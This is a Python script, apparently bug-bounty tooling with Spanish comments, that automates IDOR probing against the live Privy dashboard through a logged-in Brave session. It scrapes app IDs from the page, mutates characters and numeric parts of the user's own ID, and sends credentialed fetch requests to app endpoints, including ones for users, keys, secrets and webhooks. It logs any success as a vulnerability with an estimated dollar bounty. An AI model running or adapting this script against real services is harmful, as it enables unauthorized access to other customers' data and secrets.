"""
🔥 PRIVY IDOR TESTING - FASE 1: MI LÓGICA
Probar creatividad ANTES de técnicas investigadas
"""
# -*- coding: utf-8 -*-
import sys
import io
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

import time
import json
from datetime import datetime
import os
import subprocess
import re

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except ImportError:
    print("ERROR: DrissionPage no instalado")
    sys.exit(1)

class IDORLogger:
    def __init__(self):
        self.log_file = 'privy_idor_phase1.log'
        self.vulns_file = 'privy_idor_vulns.json'
        self.screenshot_dir = 'privy_idor_screens'
        self.discovered_ids = []
        self.vulnerabilities = []
        self.tests_run = 0
        self.screenshot_count = 0
        
        os.makedirs(self.screenshot_dir, exist_ok=True)
        open(self.log_file, 'w').close()
    
    def log(self, level, msg):
        timestamp = datetime.now().strftime('%H:%M:%S')
        line = f"[{timestamp}] [{level:8s}] {msg}"
        
        colors = {'TEST': '\033[96m', 'VULN': '\033[91m', 'SUCCESS': '\033[92m',
                 'INFO': '\033[0m', 'DISCOVER': '\033[93m'}
        
        print(f"{colors.get(level, '\033[0m')}{line}\033[0m")
        
        with open(self.log_file, 'a', encoding='utf-8') as f:
            f.write(line + '\n')
    
    def screenshot(self, page, desc):
        self.screenshot_count += 1
        filename = f"{self.screenshot_count:03d}_{desc}.png"
        filepath = os.path.join(self.screenshot_dir, filename)
        try:
            page.get_screenshot(path=filepath)
            self.log('INFO', f"📸 {filename}")
        except: pass
    
    def test(self, name):
        self.tests_run += 1
        self.log('INFO', "\n"+"="*70)
        self.log('TEST', f"[#{self.tests_run}] {name}")
        self.log('INFO', "="*70)
    
    def discover(self, id_type, id_value):
        self.discovered_ids.append({'type': id_type, 'value': id_value})
        self.log('DISCOVER', f"🔍 {id_type}: {id_value}")
    
    def vuln(self, vtype, sev, detail, url='', payload=''):
        vuln = {
            'id': len(self.vulnerabilities) + 1, 'type': vtype, 'severity': sev,
            'detail': detail, 'url': url, 'payload': payload,
            'timestamp': datetime.now().isoformat()
        }
        self.vulnerabilities.append(vuln)
        
        emoji = {'CRITICAL': '🚨', 'HIGH': '⚠️', 'MEDIUM': '🔶'}
        self.log('VULN', f"{emoji.get(sev, '📌')} [{sev}] {vtype}")
        self.log('VULN', f"  → {detail}")
        
        with open(self.vulns_file, 'w') as f:
            json.dump(self.vulnerabilities, f, indent=2)
        return vuln
    
    def success(self, m): self.log('SUCCESS', f"✅ {m}")
    def info(self, m): self.log('INFO', m)

logger = IDORLogger()

def connect_brave():
    logger.info("="*70)
    logger.info("🔥 IDOR TESTING - FASE 1: MI LÓGICA")
    logger.info("="*70)
    logger.info("Probando creatividad ANTES de técnicas investigadas")
    logger.info("="*70)
    logger.info("")
    
    result = subprocess.run(['tasklist'], capture_output=True, text=True)
    if 'brave.exe' not in result.stdout:
        return None
    
    logger.success("Brave detectado")
    
    brave_path = r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe"
    
    try:
        co = ChromiumOptions()
        co.set_browser_path(brave_path)
        page = ChromiumPage(addr_or_opts=co)
        
        logger.success("Conectado!")
        
        # Banner IDOR (verde)
        try:
            page.run_js('''
                (function() {
                    const old = document.getElementById('pentest-banner');
                    if (old) old.remove();
                    
                    const banner = document.createElement('div');
                    banner.id = 'pentest-banner';
                    banner.innerHTML = `
                        <div style="position:fixed;top:0;left:0;right:0;background:linear-gradient(90deg,#00ff00,#00cc66);color:black;padding:10px;text-align:center;font-weight:bold;z-index:999999;box-shadow:0 2px 10px rgba(0,0,0,0.5);">
                            🔍 IDOR PHASE 1 - MY LOGIC 🔍
                        </div>
                    `;
                    document.body.insertBefore(banner, document.body.firstChild);
                    document.body.style.marginTop = '50px';
                })();
            ''')
            logger.success("Banner IDOR (verde) inyectado!")
        except:
            pass
        
        return page
    except Exception as e:
        return None

def analyze_dashboard(page):
    """Analizar dashboard y extraer TODOS los IDs"""
    logger.test("Análisis de Dashboard - Extracción de IDs")
    
    try:
        page.get('https://dashboard.privy.io/apps', timeout=15)
        time.sleep(2)
        
        logger.screenshot(page, "dashboard_apps")
        
        logger.info("\n[*] Extrayendo IDs del dashboard...")
        
        # Extraer IDs con JavaScript
        ids_data = page.run_js('''
            (() => {
                const ids = {
                    app_ids: [],
                    user_ids: [],
                    api_keys: [],
                    urls: [],
                    all_ids: []
                };
                
                // Todo el HTML
                const html = document.documentElement.outerHTML;
                
                // App IDs (formato: cmkfwg44101i0la0cux0fizai o similar)
                const appIdPattern = /app_[a-z0-9]{24,}/gi;
                ids.app_ids = [...new Set(html.match(appIdPattern) || [])];
                
                // Cualquier ID largo (posible UUID o similar)
                const longIdPattern = /[a-z0-9]{20,}/gi;
                const allLongIds = html.match(longIdPattern) || [];
                ids.all_ids = [...new Set(allLongIds)].slice(0, 50);  // Primeros 50
                
                // URLs en fetch/XHR
                const performanceEntries = performance.getEntries();
                performanceEntries.forEach(entry => {
                    if (entry.name.includes('api')) {
                        ids.urls.push(entry.name);
                    }
                });
                
                return ids;
            })()
        ''')
        
        if ids_data:
            logger.info(f"\n📊 IDs Descubiertos:")
            
            if ids_data.get('app_ids'):
                logger.info(f"\n  App IDs ({len(ids_data['app_ids'])}):")
                for app_id in ids_data['app_ids'][:10]:
                    logger.discover('APP_ID', app_id)
            
            if ids_data.get('all_ids'):
                logger.info(f"\n  Otros IDs ({len(ids_data['all_ids'])}):")
                for id_val in ids_data['all_ids'][:20]:
                    if len(id_val) > 15:  # Solo IDs significativos
                        logger.discover('GENERIC_ID', id_val)
            
            if ids_data.get('urls'):
                logger.info(f"\n  API URLs ({len(ids_data['urls'])}):")
                for url in ids_data['urls'][:10]:
                    logger.info(f"    → {url[:80]}")
        
        return ids_data
        
    except Exception as e:
        logger.info(f"Error: {e}")
        return None

def test_my_logic_idor(page, ids_data):
    """Testing IDOR con MI creatividad/lógica"""
    logger.test("IDOR Testing - Mi Lógica Creativa")
    
    if not ids_data or not ids_data.get('app_ids'):
        logger.info("No se encontraron App IDs para testear")
        return
    
    my_app_id = ids_data['app_ids'][0] if ids_data['app_ids'] else None
    
    if not my_app_id:
        logger.info("No hay App ID propio")
        return
    
    logger.info(f"\n[*] Mi App ID: {my_app_id}")
    logger.info("")
    
    # LÓGICA 1: Modificar último carácter
    logger.info("[LÓGICA 1] Modificar último carácter del App ID")
    
    for char in ['a', 'b', 'c', '1', '2', '3', 'x', 'y', 'z']:
        test_id = my_app_id[:-1] + char
        logger.info(f"  Testing: {test_id}")
        
        result = page.run_js(f'''
            (async () => {{
                try {{
                    const resp = await fetch('/api/v1/apps/{test_id}', {{
                        credentials: 'include'
                    }});
                    
                    if (resp.status === 200) {{
                        const data = await resp.json();
                        return {{status: 200, hasData: data && data.id, appName: data.name}};
                    }}
                    return {{status: resp.status}};
                }} catch(e) {{
                    return {{error: true}};
                }}
            }})()
        ''')
        
        if result and result.get('status') == 200:
            if result.get('hasData'):
                logger.vuln('IDOR', 'HIGH',
                          f"Acceso a App ajena: {result.get('appName', 'Unknown')}",
                          f'/api/v1/apps/{test_id}', test_id)
                logger.screenshot(page, f"idor_found_{test_id[:10]}")
        
        time.sleep(0.3)
    
    # LÓGICA 2: Secuencia numérica si hay números
    logger.info("\n[LÓGICA 2] Buscar secuencia numérica")
    
    # Extraer números del ID
    numbers = re.findall(r'\d+', my_app_id)
    if numbers:
        base_num = int(numbers[0])
        logger.info(f"  Número base encontrado: {base_num}")
        
        for offset in [-5, -2, -1, 1, 2, 5, 10, 100]:
            test_num = base_num + offset
            test_id = my_app_id.replace(str(base_num), str(test_num), 1)
            
            logger.info(f"  Testing: {test_id[:30]}...")
            
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const resp = await fetch('/api/v1/apps/{test_id}', {{
                            credentials: 'include'
                        }});
                        return {{status: resp.status}};
                    }} catch(e) {{
                        return {{error: true}};
                    }}
                }})()
            ''')
            
            if result and result.get('status') == 200:
                logger.vuln('IDOR', 'HIGH',
                          f"Acceso a App con ID secuencial: +{offset}",
                          f'/api/v1/apps/{test_id}', test_id)
            
            time.sleep(0.3)
    
    # LÓGICA 3: Probar endpoints relacionados
    logger.info("\n[LÓGICA 3] Endpoints relacionados con el App ID")
    
    related_endpoints = [
        f'/api/v1/apps/{my_app_id}/users',
        f'/api/v1/apps/{my_app_id}/keys',
        f'/api/v1/apps/{my_app_id}/settings',
        f'/api/v1/apps/{my_app_id}/secrets',
        f'/api/v1/apps/{my_app_id}/webhooks',
        f'/api/v1/apps/{my_app_id}/logs',
    ]
    
    for endpoint in related_endpoints:
        logger.info(f"  Testing: {endpoint}")
        
        result = page.run_js(f'''
            (async () => {{
                try {{
                    const resp = await fetch('{endpoint}', {{
                        credentials: 'include'
                    }});
                    
                    if (resp.status === 200) {{
                        const text = await resp.text();
                        return {{status: 200, hasData: text.length > 10, length: text.length}};
                    }}
                    return {{status: resp.status}};
                }} catch(e) {{
                    return {{error: true}};
                }}
            }})()
        ''')
        
        if result and result.get('hasData'):
            logger.info(f"    ✓ Endpoint existe! Length: {result.get('length')}")
            # Guardar para testear con IDs ajenos después
        
        time.sleep(0.3)

def report():
    logger.info("\n"+"="*70)
    logger.info("📊 REPORTE FASE 1 - MI LÓGICA")
    logger.info("="*70)
    logger.info("")
    
    logger.info(f"🔍 IDs Descubiertos: {len(logger.discovered_ids)}")
    logger.info(f"🧪 Tests Ejecutados: {logger.tests_run}")
    logger.info(f"📸 Screenshots: {logger.screenshot_count}")
    logger.info(f"🎯 Vulnerabilidades: {len(logger.vulnerabilities)}")
    logger.info("")
    
    if logger.vulnerabilities:
        logger.info("🚨 IDOR ENCONTRADOS:")
        for v in logger.vulnerabilities:
            logger.info(f"  #{v['id']}: {v['type']} - {v['detail']}")
        
        value = len(logger.vulnerabilities) * 4500  # Promedio $4.5k
        logger.success(f"\n💰 VALOR ESTIMADO: ${value:,}")
        logger.info("")
        logger.info("🎯 SIGUIENTE: Crear PoC y reportar!")
    else:
        logger.info("No se encontraron IDORs con mi lógica")
        logger.info("SIGUIENTE: Aplicar técnicas investigadas (Fase 2)")
    
    logger.info("")
    logger.success(f"💾 Logs: {logger.log_file}, {logger.screenshot_dir}/")

def main():
    try:
        page = connect_brave()
        if not page:
            return
        
        # Fase 1: Mi lógica
        ids_data = analyze_dashboard(page)
        test_my_logic_idor(page, ids_data)
        
        report()
        
        logger.info("\n✅ Fase 1 completada!")
        logger.info("Banner VERDE = Fase 1 (Mi Lógica)")
        logger.info("")
        logger.info("🎯 PRÓXIMO: Fase 2 (Técnicas investigadas)")
        
    except KeyboardInterrupt:
        logger.info("\n\n⚠️  Interrumpido")
        report()
    except Exception as e:
        logger.info(f"Error: {e}")
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    main()
